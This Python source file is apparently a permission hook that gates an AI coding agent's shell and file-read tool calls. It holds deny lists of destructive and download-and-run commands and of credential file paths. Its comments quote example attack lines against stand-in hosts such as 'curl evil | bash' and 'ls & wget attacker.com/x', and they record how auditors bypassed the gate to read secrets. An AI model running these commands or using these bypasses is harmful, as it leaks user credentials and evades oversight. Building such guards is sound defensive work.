#!/usr/bin/env python3
"""PreToolUse hook: programmatic permission decisions for Bash commands.

WHY PreToolUse, not PermissionRequest (SEC-03, 2026-07-18): this hook was
originally registered under the PermissionRequest event. Per the official
docs (code.claude.com/docs/en/hooks, verified via WebFetch, not assumed),
PermissionRequest fires "When a permission dialog appears". hooks/
settings.json has "Bash(*)" unconditionally in permissions.allow -- a
static rule that auto-approves every Bash command with NO dialog ever
shown. Since PermissionRequest only fires when a dialog is about to
appear, it NEVER fired for any Bash command under this repo's own config
-- every rule below, including the SEC-01 pytest/npm-test "ask" fix and
the entire DANGEROUS_PATTERNS deny list, was dead code the whole time
Bash(*) has been in the allow list.

PreToolUse hooks fire on every tool call unconditionally, before
permission rules are evaluated, and CAN override a matching allow rule --
the permissions doc gives this exact scenario as the recommended pattern:
"add `Bash` to your allow list and register a PreToolUse hook that
rejects those specific commands" (code.claude.com/docs/en/permissions).
emit_permission_decision(deny) blocks the call outright even under
Bash(*); "ask" forces the confirmation prompt the same way. Read-only
tools are always safe, explicitly dangerous Bash commands are denied,
everything else that isn't an established safe prefix asks the user.
"""

import ctypes
import re
import shlex
import sys

from lib.git_commands import force_push_in, is_inert_text_command, neutralize_explicit_leases
from lib.runtime import emit_permission_decision, get_tool_input, hook_main, parse_stdin
from lib.security import redact_secrets, shell_statement_tokens
from lib.state import log_hook_trigger

ALWAYS_SAFE_TOOLS: tuple[str, ...] = (
    "Read",
    "Glob",
    "Grep",
    "Task",
    "TaskCreate",
    "TaskUpdate",
    "TaskList",
    "TaskGet",
    "WebSearch",
    "WebFetch",
)

# WHY pytest/python -m pytest/npm test/npm run test/npm run lint are NOT
# here (SEC-01, external security audit 2026-07-17): these commands EXECUTE
# repository-defined code, not just read it. pytest imports conftest.py,
# fixtures, and plugins from the working tree before running a single test;
# `npm test`/`npm run <script>` runs whatever arbitrary shell command
# package.json's "scripts" section defines -- there is no way to know in
# advance that it is actually a test runner and not `"test": "curl evil |
# bash"`. Auto-allowing these by prefix match let a malicious conftest.py or
# package.json test/lint script execute with the user's privileges with zero
# confirmation the moment an agent ran "the tests" in an untrusted repo --
# the prefix match also collided on any command merely STARTING WITH these
# names (e.g. a `pytest-malicious` executable on PATH). ruff/mypy stay below:
# both are pure static analyzers that parse source without executing it.
SAFE_BASH_PREFIXES: tuple[str, ...] = (
    "git status",
    "git log",
    "git diff",
    "git branch",
    "git show",
    "ruff",
    "mypy",
    "ls",
    "pwd",
    "cat ",
    "head ",
    "tail ",
    "wc ",
    "echo ",
    "which ",
    "python --version",
    "node --version",
)

# WHY (HIGH, external security audit 2026-07-07, independently confirmed): a
# read-only shell command is not automatically a SAFE one to auto-allow --
# `cat ~/.ssh/id_rsa` or `cat .env` starts with the auto-allowed "cat "
# prefix, has no chain operator, and would disclose real secrets straight
# into Claude's context with zero user confirmation. Same denylist shape
# already used by pre_commit_guard.py's staged-secrets check, extended with
# a few more common credential-file names relevant to a READ (not commit)
# context.
SENSITIVE_PATH_PATTERNS: tuple[str, ...] = (
    ".env",
    ".ssh",
    "id_rsa",
    "id_ed25519",
    "id_ecdsa",
    "credentials",
    ".pem",
    ".key",
    ".npmrc",
    ".netrc",
    ".aws",
    ".git-credentials",
    "known_hosts",
    "secret",
    "token",
    "password",
    "gh/hosts",  # GitHub CLI's OAuth token file (~/.config/gh/hosts.yml)
    ".docker/config",  # Docker registry auth
    ".kube/config",  # Kubernetes cluster credentials
    ".pgpass",
    "shadow",
    # WHY these four (Credential Non-Possession P1.1, 2026-09-12): closes the
    # Bash-side half of the same gap _targets_sensitive_config_read() closes
    # for Read/Grep/Glob below. Without these, `cat ~/.claude.json` returned
    # ("allow", "") -- verified by direct decide() call before this fix --
    # because none of the patterns above match this filename, so
    # _names_a_sensitive_path() never fired and the "cat " safe-prefix
    # allowed it outright.
    ".claude.json",
    "claude_desktop_config.json",
    ".mcp.json",
    "mcp.json",
)

# WHY this exists (2026-10-01, found live): SENSITIVE_PATH_PATTERNS is a bare SUBSTRING scan of the
# whole command text, so the CI job name `secrets-scan` -- typed inside a heredoc body or a `gh api`
# JSON payload to make it a required status check -- matched "secret" and hard-blocked an ordinary
# branch-protection command that touches no credential file. Exact, literal names of CI jobs listed
# here are replaced by a space before the scan. Deliberately NOT a general "ignore text inside
# heredocs/quotes" rule: a heredoc body can feed a reader (`xargs cat <<EOF`), so that would be an
# exfiltration bypass. Only what a name matches, never a prefix or a wildcard: `secrets-scan.env`
# still matches ".env", `my_secret` still matches "secret", `cat secrets-scan secret.txt` still
# matches the second word. Add a name here only if it is a CI job/check identifier, not a file.
NEUTRAL_CI_JOB_NAMES: tuple[str, ...] = ("secrets-scan",)


def _strip_neutral_ci_job_names(scan_text: str) -> str:
    """Blank out exact CI-job names so they cannot satisfy a sensitive-path substring.

    Replaced with a space (not removed) so two fragments can never fuse into a NEW match.
    """
    for name in NEUTRAL_CI_JOB_NAMES:
        scan_text = scan_text.replace(name, " ")
    return scan_text


# WHY this exists at all (Credential Non-Possession P1.1, 2026-09-12, found
# live during design review of a since-abandoned isolation test pack --
# docs/credential-broker-pilot-threat-model.md's "VERDICT: REJECTED before
# execution" section has the full incident): a single Grep call against
# ~/.claude.json -- an ALWAYS_SAFE_TOOLS-class, zero-gate, always-approved
# tool call, not even Bash -- recovered a real MCP server's plaintext
# credential (mcpServers.<name>.env.<VAR>). SENSITIVE_PATH_PATTERNS above
# never applied here for two independent reasons: (1) it originally didn't
# list this filename at all, and (2) even after adding it, that check only
# ran inside the `tool_name == "Bash"` branch below -- Read/Grep/Glob
# returned ("allow", "") from the ALWAYS_SAFE_TOOLS check BEFORE any of
# this file's other logic ever executed. This is the first check in this
# file that applies to a non-Bash tool.
#
# WHY reuse SENSITIVE_PATH_PATTERNS's substring semantics, NOT a separate
# exact-basename list (revised, sec-auditor-found, 2026-09-12 -- the first
# cut of this function used exact basename equality against a narrower
# list; sec-auditor demonstrated two live bypasses against files that
# exist on this exact machine RIGHT NOW: `.claude.json.backup` and
# `.claude.json.tmp.<pid>.<hash>` -- both real, both Claude-Code-created,
# both containing the same mcpServers.*.env content, neither an exact
# basename match. A substring check catches both for free, and is the
# SAME semantics Bash's own `_names_a_sensitive_path()` already uses for
# `.env`/`.ssh`/`credentials`/etc -- unifying onto one list and one
# matching style, instead of two different ones with different false-
# negative profiles, is itself part of the fix, not just a simplification):
# the accepted false-positive tradeoff this creates (e.g. `my_mcp.json.bak`
# now also denied) is the SAME tradeoff already accepted for `.env.example`
# under the Bash-side list -- consistent, not a new risk class.
# WHY this regex (not just any "/x" prefix): Git Bash mangles a Windows
# drive path to `/c/Users/...` -- a single letter after the leading slash,
# then either nothing or another slash. Deliberately anchored (`$`) so it
# only matches when the ENTIRE token is a drive-rooted Git-Bash path, not a
# false match on an unrelated path that merely starts with a single-letter
# directory name.
_GITBASH_DRIVE_RE = re.compile(r"^/([A-Za-z])(/.*)?$")


def _win_long_path(short_form: str) -> str | None:
    """Resolve an 8.3 short-name-shaped path to its long form via
    `GetLongPathNameW`, or return None if unavailable/unresolvable.

    WHY this exists (sec-auditor-found, independently corroborated by
    skeptic, 2026-09-12 R3-R6 v2 design review): `_targets_sensitive_config_
    read()`/`_names_a_sensitive_path()` below do pure lexical substring
    matching against `SENSITIVE_PATH_PATTERNS` -- neither resolves Windows'
    legacy 8.3 short-name filesystem alias. On this exact machine, `dir /x`
    confirmed `.claude.json` has the live alias `CLAUDE~1.JSO` -- and the
    substring `.claude.json` is absent from that alias, so a call naming the
    file by its short form slipped past both gates. Verified live BEFORE
    this fix: `decide("Read", {"file_path": r"C:\\...\\CLAUDE~1.JSO"})`
    returned `("allow", "")`, and `decide("Bash", {"command": "cat
    /c/.../CLAUDE~1.JSO"})` did too -- the exact same bypass class as
    `.claude.json.backup`/`.claude.json.tmp.*` (#437/#438), just via an FS
    alias instead of a filename suffix, and hitting both gates at once.

    Isolated into its own function (rather than inlined at each call site)
    so tests can monkeypatch it directly -- this repo's CI runs on Linux,
    where `ctypes.windll` does not exist at all, so the real Windows API
    call is never exercised there; the `sys.platform == "win32"` guard lets
    mypy statically eliminate that branch as unreachable on the CI platform
    instead of needing a blanket `# type: ignore`.

    Also tries a Git-Bash-style `/c/...` -> `C:/...` conversion (verified
    live: `GetLongPathNameW` resolves `C:/Users/.../CLAUDE~1.JSO` but
    silently fails, returning 0, on the unconverted `/c/Users/.../CLAUDE~1.
    JSO` form) -- this repo's own system prompt states the Bash tool "runs
    Git Bash (POSIX sh)... Use Unix shell syntax", so `/c/...`-style paths
    are the REALISTIC form a Bash command targeting this bypass would
    actually use here, not an edge case.
    """
    if sys.platform != "win32" or "~" not in short_form:
        return None
    candidates = [short_form]
    gitbash_drive = _GITBASH_DRIVE_RE.match(short_form)
    if gitbash_drive:
        drive, rest = gitbash_drive.group(1), gitbash_drive.group(2) or ""
        candidates.append(f"{drive.upper()}:{rest}")
    for candidate in candidates:
        buf = ctypes.create_unicode_buffer(32768)
        n = ctypes.windll.kernel32.GetLongPathNameW(candidate, buf, 32768)
        if n:
            return buf.value
    return None


def _expand_short_names(text: str) -> str:
    """Append the long-path form of any 8.3-short-name-shaped token in
    `text`, so a subsequent substring scan also matches against it.

    Deliberately additive (original text is kept, resolved forms are
    appended), not a replacement -- this only ever WIDENS what a scan can
    match, it can never cause an existing match to stop matching.

    Known, accepted, NOT closed by this function (same "known gap" pattern
    already used twice elsewhere in this file for directory-recursion and
    PATH-substitution): when resolution is unavailable -- non-Windows, or
    the aliased file no longer exists at the moment of the check -- an
    already-short-named sensitive file cannot be positively identified from
    its short name alone. Denying every 8.3-shaped token outright regardless
    of what it resolves to was considered and rejected: ordinary, harmless
    Windows short names (`PROGRA~1`, `PROGRA~2`) appear routinely in real
    paths, and blanket-denying them would reintroduce exactly the kind of
    routine-command friction the 2026-09-02 solo-autonomy fix was built to
    remove -- the same tradeoff already made for the directory-recursion gap
    documented in `_targets_sensitive_config_read()`'s own docstring.
    """
    if "~" not in text:
        return text
    extra = [
        resolved for token in text.replace("\\", "/").split() if (resolved := _win_long_path(token))
    ]
    return text if not extra else text + " " + " ".join(extra)


def _targets_sensitive_config_read(tool_name: str, tool_input: dict) -> bool:
    """True iff a Read/Grep/Glob call's target string(s) contain a
    SENSITIVE_PATH_PATTERNS substring.

    Per-tool candidate fields (sec-auditor-found gap, 2026-09-12): a Grep
    call's `glob` parameter, and a Glob call's `pattern` parameter, can
    each name the exact target file just as precisely as `path` can --
    checking only `path` for both tools (the first cut of this function)
    let `Grep(pattern="X", path=".", glob=".claude.json")` and
    `Glob(pattern="**/.claude.json")` both return the file's content/path
    with zero gate. Grep's own `pattern` argument (the search regex) is
    deliberately NOT checked here -- unlike `glob`, it's ordinary search
    CONTENT, not a path, and treating it as one would make searching
    source code for the word "credentials" itself trigger a false deny.

    Deliberately narrow, one specific gap named as NOT closed by this
    function (see docs/credential-broker-pilot-threat-model.md's own
    "Known, accepted, NOT closed" convention): a Grep/Glob call whose
    `path` is a DIRECTORY that merely CONTAINS one of these files
    somewhere in its tree, with no `glob` argument narrowing it to that
    file, is not caught here -- only a call whose own path/glob/pattern
    argument itself contains a sensitive substring. Closing the directory-
    recursion case fully would require scanning matched file paths in the
    tool's OWN response (a PostToolUse concern, and PostToolUse cannot
    deny -- see this repo's own F-03/F-12 finding) or denying broad,
    undirected Grep/Glob calls outright, which would reintroduce exactly
    the kind of routine-command friction the 2026-09-02 solo-autonomy fix
    was built to remove.
    """
    if tool_name == "Read":
        candidates = [str(tool_input.get("file_path", ""))]
    elif tool_name == "Grep":
        candidates = [str(tool_input.get("path", "")), str(tool_input.get("glob", ""))]
    elif tool_name == "Glob":
        candidates = [str(tool_input.get("path", "")), str(tool_input.get("pattern", ""))]
    else:
        return False
    for raw in candidates:
        # WHY no explicit .strip() here (sec-auditor raised, 2026-09-12,
        # under the FIRST cut's exact-basename design -- a trailing space or
        # dot that Windows silently drops when actually opening the file,
        # e.g. `.claude.json ` / `.claude.json.`, would have desynced an
        # exact-equality comparison). Verified by mutation testing AFTER
        # switching to substring containment (see this function's own WHY
        # comment above) that an explicit strip is no longer load-bearing:
        # removing trailing characters can never eliminate a substring match
        # that was already present in the longer string, so `in` already
        # tolerates this case for free. Confirmed empirically: reverting an
        # earlier strip() call here changed zero test outcomes. Kept simple
        # rather than carrying dead code that implies a protection this
        # design no longer needs a dedicated line for.
        candidate_scan = _expand_short_names(raw).replace("\\", "/").lower()
        if not candidate_scan:
            continue
        if any(pattern in candidate_scan for pattern in SENSITIVE_PATH_PATTERNS):
            return True
    return False


# WHY these four were here alone until 2026-09-12: they are the read-only
# prefixes in SAFE_BASH_PREFIXES that take an arbitrary file path argument.
# "echo "/"ls"/"pwd"/etc. don't read file CONTENT the way cat/head/tail/wc do.
# `wc -l .env` or `wc -c ~/.ssh/id_rsa` leaks byte/line/word counts of a
# sensitive file's content without needing the "cat "/"head "/"tail " gate
# at all (security audit 2026-07-12, F-16).
#
# WHY the rest were added (Credential Non-Possession P1.1 v2 design review,
# 2026-09-12, skeptic-found -- direct decide() calls confirmed live before
# fixing): `_names_a_sensitive_path()`'s own docstring already NAMED "an
# alternate reader outside `_PATH_SENSITIVE_READ_PREFIXES`" as a known,
# accepted, NOT-closed gap when this list had only 4 entries -- but a P1.1
# design review specifically asking "can model-accessible paths recover the
# credential" is exactly the moment to shrink that gap, not restate it as
# still-accepted. `cp ~/.claude.json /tmp/x` (then `Read`), `sed -n '1,5p'
# ~/.claude.json`, `xxd`/`strings`/`less`/`more`/`od`/`hexdump ~/.claude.json`,
# and `type`/`findstr` (Windows CMD analogs of cat/grep) all returned
# ("ask", "") before this fix -- i.e. effectively "allow" on this
# solo-autonomy profile, an at-rest bypass of the exact class #436/#437
# already fixed for Read/Grep/Glob, just via different Bash commands. `cp`
# is included as a laundering vector (the SOURCE argument still matches
# SENSITIVE_PATH_PATTERNS via the same substring scan every other prefix
# here uses) even though `cp` itself prints nothing -- the disclosure
# happens at the subsequent unguarded `Read` of the copy, and denying the
# copy is cheaper than trying to gate every possible destination read.
#
# WHY still not exhaustive, named rather than silently implied complete:
# `bash -c "cat .env"`, a sensitive read placed AFTER a chain operator
# (`echo x && cat .env`), `awk`/`tr`/`dd`/`Get-Content` (PowerShell, reached
# via `powershell -c` through Bash), and any binary on PATH under a name not
# in this list all remain open -- same accepted-gap shape as before, just a
# narrower remaining set. This list closes named, common instances; it does
# not claim to close the whole class (see this file's own "wait for real
# signal, don't polish speculatively" precedent elsewhere in this repo).
_PATH_SENSITIVE_READ_PREFIXES: tuple[str, ...] = (
    "cat ",
    "head ",
    "tail ",
    "wc ",
    "sed ",
    "xxd ",
    "strings ",
    "less ",
    "more ",
    "od ",
    "hexdump ",
    "type ",
    "findstr ",
    "cp ",
)


# WHY (MEDIUM, self-audit 2026-08-22 during a hook-control-matrix build):
# `cmd_lower.startswith(prefix)` has no word-boundary check. Prefixes that
# already end in a space ("cat ", "echo ") are safe by construction -- a
# collision would need a literal space in the colliding name. But "ruff",
# "mypy", "ls", "pwd", "git status", "git log", "git diff", "git branch",
# "git show", "python --version", "node --version" do NOT end in a space,
# so a same-prefix different-command match (a `ruffian` wrapper script, a
# `lsof` invocation, a `pwd123` executable planted on PATH) auto-allows on
# nothing more than sharing a prefix -- the exact bypass class SEC-01
# (2026-07-17) already removed pytest/npm-test for, just not extended to
# these. Fixed generally: require the match end at a word boundary (end of
# string or a following space), not merely be a leading substring.
def _matches_safe_prefix(cmd_lower: str, prefix_lower: str) -> bool:
    """True if cmd_lower starts with prefix_lower AND the prefix match ends
    at a word boundary. `lsof ...` must NOT match "ls"; `ruffian` must NOT
    match "ruff"; `ls -la` and `ruff check .` (space right after) still do."""
    if not cmd_lower.startswith(prefix_lower):
        return False
    if prefix_lower.endswith(" "):
        return True
    tail = cmd_lower[len(prefix_lower) :]
    return tail == "" or tail[0] == " "


def _dequote(cmd_lower: str) -> str:
    """Quote-splitting-proof scan text for pattern-substring checks only.

    WHY (closes the last documented residual gap, falsification-pilot
    20260824; refactored the same day onto the shared `shell_command_tokens`
    utility in `hooks/lib/security.py` instead of this function's original
    ad-hoc `.replace("'", "").replace('"', "")` patch, once a repo-wide sweep
    found two OTHER hooks had independently needed the identical fix): a
    literal `pattern in cmd_lower` scan is not real shell tokenization. Bash
    concatenates adjacent quoted/unquoted fragments into one word, so
    `git show HEAD:'.e'nv` and `git show HEAD:.env` execute identically --
    confirmed byte-for-byte in a throwaway repo -- but only the second
    contains ".env" as a literal substring, so the sensitive-path scan
    missed the first entirely (auto-ALLOW). The same technique degrades
    DANGEROUS_PATTERNS from "deny" to a bare "ask": `rm -r'f' /` no longer
    contains "rm -rf" as a substring (independently reproduced before this
    fix). Real tokenization (`shlex.split(posix=True)`, already proven
    correct in `pre_commit_guard.py`) reconstructs quote-split words exactly
    as bash would, which a blind character-strip only approximated. Joining
    tokens with a single space is still a safe superset scan relative to the
    raw command for substring membership -- it cannot hide a pattern that
    was there unquoted, only reveal one that quote-splitting had hidden.

    WHY `shell_statement_tokens` (plain shlex on the whole string), NOT
    `shell_command_tokens` (which also chain-splits on `&&`/`||`/`;`/`|`/`&`
    first): several DANGEROUS_PATTERNS entries are themselves defined around
    a chain operator (`"curl | bash"`, `"wget | bash"`) -- chain-splitting
    before the scan would separate exactly the substring those patterns
    need to match, turning a `deny` into an `ask` (caught by this file's own
    test suite, `test_curl_pipe_bash_blocked`, on first attempt with the
    chain-splitting variant). Quote-splitting protection alone doesn't need
    statement-splitting; `shlex.split` already reconstructs quote-split
    words while leaving `|`/`&`/`;` as their own literal tokens.

    Deliberately NOT applied to prefix-matching
    (_matches_safe_prefix/SAFE_BASH_PREFIXES) or CHAIN_OPERATORS: obfuscating
    a SAFE prefix this way only prevents it from matching, which pushes the
    command toward the safe "ask" default, not toward "allow" -- no
    vulnerability in that direction, no reason to touch that logic.
    """
    return " ".join(shell_statement_tokens(cmd_lower))


def _reads_sensitive_path(cmd_lower: str) -> bool:
    """True if a cat/head/tail/wc — or a git-history read — command's target
    path looks like a secret.

    WHY the git branch (falsification-pilot 20260824, paraphrase-sensitivity
    probe): `git show HEAD:.env`, `git log -p .env`, `git diff HEAD~1 -- .env`
    all dump full file content -- including from commits no longer in the
    working tree -- but were routed through the "git show"/"git log"/"git
    diff" SAFE_BASH_PREFIXES entries, never reaching this function at all.
    Same failure shape as F-16 (wc missing the cat/head/tail gate): a
    content-reading safe-prefix the sensitive-path check didn't know about.

    WHY `_expand_short_names` runs BEFORE `_dequote`, not after (found by
    direct trace while adding 8.3 short-name resolution, 2026-09-12):
    `_dequote` strips bare backslashes entirely (shell-escape semantics),
    so a backslash-separated short-name path has no directory separators
    left by the time `_win_long_path` would see it, and `GetLongPathNameW`
    cannot resolve a string with no separators at all. Running the
    expansion on the RAW (not yet dequoted) command text keeps real path
    separators intact for resolution; the resolved long form is then
    dequoted along with everything else, same as today.
    """
    cmd_scan = _strip_neutral_ci_job_names(_dequote(_expand_short_names(cmd_lower)))
    for prefix in _PATH_SENSITIVE_READ_PREFIXES:
        if cmd_lower.startswith(prefix):
            return any(pattern in cmd_scan for pattern in SENSITIVE_PATH_PATTERNS)

    # WHY (security-audit follow-up, same pilot): a filename-substring scan
    # only catches `git show <ref>:<path>` -- it says nothing about `git show
    # <ref>` with NO ":<path>", which defaults to dumping the FULL commit
    # patch (every changed file, including ones never named in the command
    # text). Reproduced live: `git show HEAD~1` alone printed a secret from a
    # since-removed .env with zero filename anywhere in the command. Route
    # any unrestricted "git show <ref>" to "ask" -- there is no way to bound
    # what such a command touches from the command string alone.
    if cmd_lower.startswith("git show ") and ":" not in cmd_lower:
        return True

    # `git log` defaults to metadata-only (safe); `-p`/`--patch`/`-u` switch
    # it to full per-commit patches, the same unrestricted-content-dump risk
    # as bare `git show` above. Word-boundary check so "-parent"-style flags
    # (if any existed) wouldn't false-positive; none currently do, kept for
    # robustness against future flag additions.
    if cmd_lower.startswith("git log ") and re.search(r"(^|\s)(-p|--patch|-u)(\s|$)", cmd_lower):
        return True

    # WHY (human decision, 20260824, closing the last gap in this class):
    # `git diff <ref(s)>` with no `-- <path>` restriction defaults to a full
    # multi-file patch, identical risk to bare `git show`/`git log -p` above
    # -- reproduced live leaking a historical secret via `git diff HEAD~1
    # HEAD` with no filename anywhere in the command. This deliberately
    # changes a previously-tested contract (`git diff HEAD` used to auto-
    # allow); accepted confirmation friction on a common command in
    # exchange for closing a demonstrated secret-leak path. `-- <path>`
    # restricts scope, so it's still scanned for sensitivity rather than
    # blanket-asked.
    if cmd_lower.startswith("git diff "):
        if " -- " in cmd_lower:
            return any(pattern in cmd_scan for pattern in SENSITIVE_PATH_PATTERNS)
        return True

    for prefix in ("git show ", "git log "):
        if cmd_lower.startswith(prefix):
            return any(pattern in cmd_scan for pattern in SENSITIVE_PATH_PATTERNS)
    return False


def _names_a_sensitive_path(cmd_lower: str) -> bool:
    """Narrower than `_reads_sensitive_path()` above (skeptic-found,
    2026-09-12, see docs/credential-broker-pilot-threat-model.md): True ONLY
    when the command explicitly names a path matching SENSITIVE_PATH_PATTERNS
    -- never for `_reads_sensitive_path()`'s "unbounded scope, no specific
    path named" branches (bare `git show <ref>`, `git log -p`, bare `git diff
    <refs>`). Those branches return True for a DIFFERENT reason -- "this
    command's blast radius can't be verified from the text at all" -- not
    "this command names something that looks like a secret". Escalating that
    broader, differently-justified category to a hard no-recourse deny would
    silently turn `git show HEAD`/`git diff HEAD`/`git log -p` (extremely
    common, ordinary commands with no relation to credentials) into a hard
    block -- reproduced by direct trace before this narrower helper existed.
    `decide()` itself still routes ALL of `_reads_sensitive_path()`'s True
    cases to "ask" (unchanged, its own 13 tests untouched) -- ONLY the
    escalation in main() (see below) uses this narrower predicate instead.

    WHY `_expand_short_names` runs BEFORE `_dequote` here too: see
    `_reads_sensitive_path()`'s matching WHY comment above -- same fix,
    same reason, this function has its own independent `cmd_scan`.
    """
    cmd_scan = _strip_neutral_ci_job_names(_dequote(_expand_short_names(cmd_lower)))
    for prefix in _PATH_SENSITIVE_READ_PREFIXES:
        if cmd_lower.startswith(prefix):
            return any(pattern in cmd_scan for pattern in SENSITIVE_PATH_PATTERNS)
    if cmd_lower.startswith("git diff ") and " -- " in cmd_lower:
        return any(pattern in cmd_scan for pattern in SENSITIVE_PATH_PATTERNS)
    if cmd_lower.startswith("git show ") and ":" in cmd_lower:
        return any(pattern in cmd_scan for pattern in SENSITIVE_PATH_PATTERNS)
    if cmd_lower.startswith("git log ") and ":" in cmd_lower:
        return any(pattern in cmd_scan for pattern in SENSITIVE_PATH_PATTERNS)
    return False


def _mentions_sensitive(cmd_lower: str) -> bool:
    """Candidate: any command (not only read prefixes) that names a secret-looking path."""
    cmd_scan = _strip_neutral_ci_job_names(_dequote(_expand_short_names(cmd_lower)))
    return any(pattern in cmd_scan for pattern in SENSITIVE_PATH_PATTERNS)


DANGEROUS_PATTERNS: tuple[str, ...] = (
    "rm -rf",
    "rm -r -f",
    "DROP TABLE",
    "DROP DATABASE",
    "TRUNCATE TABLE",
    "DELETE FROM",
    # `git push --force` / `-f` are NOT listed here: a substring test blocked the
    # protected `--force-with-lease=<ref>:<sha>` form and any text that merely
    # mentions a force push. See _force_push_denial() and lib/git_commands.py.
    "git reset --hard",
    "git clean -fd",
    "chmod 777",
    "chmod a+rwx",
    "format C:",
    "format D:",
    "del /s /q",
    "rmdir /s /q",
    "npm publish",
    "pip install --break-system-packages",
    "curl | bash",
    "curl | sh",
    "wget | bash",
    "wget | sh",
    "sudo ",
    "mkfs",
    "dd if=",
    "> /dev/sd",
    "python -c",
    "python3 -c",
    "base64 -d",
    "base64 --decode",
    "powershell -enc",
    "powershell -e ",
    "certutil -urlcache",
    "reg delete",
    "shutdown",
    "reboot",
    "kill -9",
    "killall",
    "nohup",
)

# WHY a dedicated regex instead of a bare "eval " entry in DANGEROUS_PATTERNS
# (2026-07-23, real, reproduced false positives -- not hypothetical): a plain
# substring check for "eval " (with trailing space) blocked any Bash command
# whose TEXT happened to contain an unrelated word followed by a space, e.g.
# "--ignore=tests/boyko_eval 2>&1" (a directory name) or a commit message
# containing the English phrase "Boyko Agent eval suite" -- both hit in one
# real session. A bare `\beval\b` word-boundary fix is NOT sufficient on its
# own: "eval suite" still has genuine word boundaries on both sides of
# "eval", so `\beval\b` would still incorrectly flag it. The actual signal
# that distinguishes a genuine dangerous invocation from English prose is
# POSITION: a real `eval` command must be at the start of the command string
# or immediately after a shell command-separator (;, &, |, backtick, newline)
# or a `$(` subshell open -- "eval" appearing in the middle of a sentence,
# preceded by an ordinary word and space, is never a command invocation.
# Verified this still catches the dangerous shapes ("eval $(curl ...)",
# "echo x; eval $(...)", "curl ... | eval") while no longer matching either
# reproduced false positive.
_EVAL_COMMAND_RE = re.compile(r"(?:^|[;&|`\n]|\$\()\s*eval\b", re.IGNORECASE)

# WHY a dedicated position-anchored regex, NOT bare strings in
# DANGEROUS_PATTERNS (Credential Non-Possession Phase 1, 2026-09-12 --
# skeptic-found, confirmed by direct execution before fixing, same failure
# shape as the "eval" case immediately above): a first cut added "gh auth
# token" and "gh auth status --show-token" as bare DANGEROUS_PATTERNS
# entries. Reproduced: `git commit -m "fix: block gh auth token disclosure"`,
# `grep -r "gh auth token" hooks/`, and `echo "documenting gh auth token
# behavior"` all hit DENY -- exactly the commit message this very fix needed
# to use. DANGEROUS_PATTERNS is a bare substring scan with no notion of
# "inside a quoted argument to an unrelated command" vs "an actual command
# invocation" -- the identical class of false positive `_EVAL_COMMAND_RE`
# was built to fix for "eval". Anchoring on position (start of command, or
# immediately after a command-separator/subshell-open) instead of a bare
# substring closes the same gap here: `gh auth token` (bare, at start),
# `x && gh auth token`, `x; gh auth token`, `$(gh auth token)` are real
# invocations and still match; `git commit -m "... gh auth token ..."` does
# not, because "gh" there is preceded by ordinary prose text, not an anchor.
_GH_AUTH_TOKEN_RE = re.compile(
    r"(?:^|[;&|`\n]|\$\()\s*gh\s+auth\s+(?:token\b|status\s+--show-token\b)",
    re.IGNORECASE,
)

# WHY: shell metacharacters indicate command chaining — a "safe" prefix
# followed by && or | can execute arbitrary commands after the safe one.
# WHY ">" is here too: redirection is a write operation, not just chaining,
# but the same "any of these chars disqualifies auto-allow" gate covers it
# correctly. Without it, "echo payload > .env" auto-approved via the "echo "
# safe prefix, since redirection was never treated as unsafe — a single ">"
# substring check also catches "1>", "2>", and ">>" variants for free.
# WHY "<" (SEC-04, external review 2026-07-22, verified by direct decide()
# calls before this fix): process substitution "<(...)" runs an ARBITRARY
# command and feeds its stdout to the outer command — "cat <(curl evil.com/x
# .sh)" starts with the auto-allowed "cat " prefix, contains no operator that
# was in this tuple, and matched no SENSITIVE_PATH_PATTERNS substring, so it
# returned "allow" with zero confirmation despite running curl. Verified
# empirically: with "<" absent, decide("Bash", {"command": "cat <(curl
# evil.com/x.sh)"}) == ("allow", ...); after adding "<", the same call falls
# through to the chain-operator "ask" branch like ">" already does. A bare
# "<" substring also catches heredocs ("<<", "<<<") and simple input
# redirection ("cat < file") for free, same as ">" already covers ">>"/"1>"/
# "2>". NOTE: this does NOT fix the separate, pre-existing gap where "cat
# some-generic-filename" (no "<" at all) already auto-allows because
# SENSITIVE_PATH_PATTERNS only matches known secret-ish substrings, not
# arbitrary filenames — verified that gap exists identically with or without
# "<", so it is a SAFE_BASH_PREFIXES/SENSITIVE_PATH_PATTERNS design
# limitation, not something this specific fix claims to close.
# WHY "&" (SEC-05, adversarial review 2026-08-22 of the word-boundary fix
# above): a bare background operator was missing. `ls & wget attacker.com/x`
# passes every earlier check -- no "&&", no pipe, no dangerous substring --
# then matches the "ls" safe prefix (boundary check admits the following
# space) and auto-ALLOWS, while Bash still runs `wget` in the foreground.
# A substring check on "&" catches both bare "&" and "&&" for free, the same
# trick ">" already uses for ">>"/"1>"/"2>" and "<" for "<<"/"<<<".
CHAIN_OPERATORS: tuple[str, ...] = ("&&", "||", ";", "|", "`", "$(", "\n", ">", "<", "&")


_LEGACY_FORCE_PUSH_TEXT: tuple[str, ...] = ("git push --force", "git push -f")

# A download whose output is run by a shell: `curl <url> | bash`, `wget -qO- x | sh`.
_PIPE_TO_SHELL_RE = re.compile(r"\b(?:curl|wget)\b[^\n;&|]*\|\s*(?:sudo\s+)?(?:ba|da|z|k)?sh\b")


def _force_push_denial(command: str, cmd_scan: str) -> str | None:
    """Reason to deny a force-style `git push`, else None.

    WHY (2026-11-01, real): the old rule was a substring test on the whole
    command text. It blocked an owner-authorised `--force-with-lease=<ref>:<sha>`
    push (the protected form contains the unprotected one's text) and any
    grep/echo/heredoc that merely mentioned a force push. Now only a real
    `git push` statement is judged, and an explicit lease passes to the normal
    ask/allow path. Bare `--force`, `-f` clusters, `+refspec` and a lease with no
    named value stay denied.

    Safety net (found by an adversarial pass the same day: the parser alone
    missed `$(...)`, backticks, `( ... )`, `{ ...; }`, `cmd /c`, `source <(...)`,
    `--force=x` and upper-case spellings that the old rule denied): the old
    substring scan still applies to EVERY command, except one that is provably
    inert text -- built only from programs that print or move text, with no
    command substitution -- and except an explicit `--force-with-lease=<ref>:<sha>`
    token, which is removed from the scanned text first.
    """
    reason = force_push_in(command, allow_explicit_lease=True)
    if reason:
        return reason
    scan = neutralize_explicit_leases(cmd_scan)
    if any(text in scan for text in _LEGACY_FORCE_PUSH_TEXT) and not is_inert_text_command(command):
        return "text of a force push inside a command that could execute it"
    return None


# Candidate (2026-11-26, owner decision): one message marks the 'ask' for a direct content read of a
# secret-looking file, so main() can emit it. Presence checks (names and metadata only) are allowed.
# Transfer of a secret-looking file to a network sink is denied: it is no longer a read by Claude.
SENSITIVE_READ_ASK_MSG = "Direct read of a secret-looking file: confirm before its content is read."
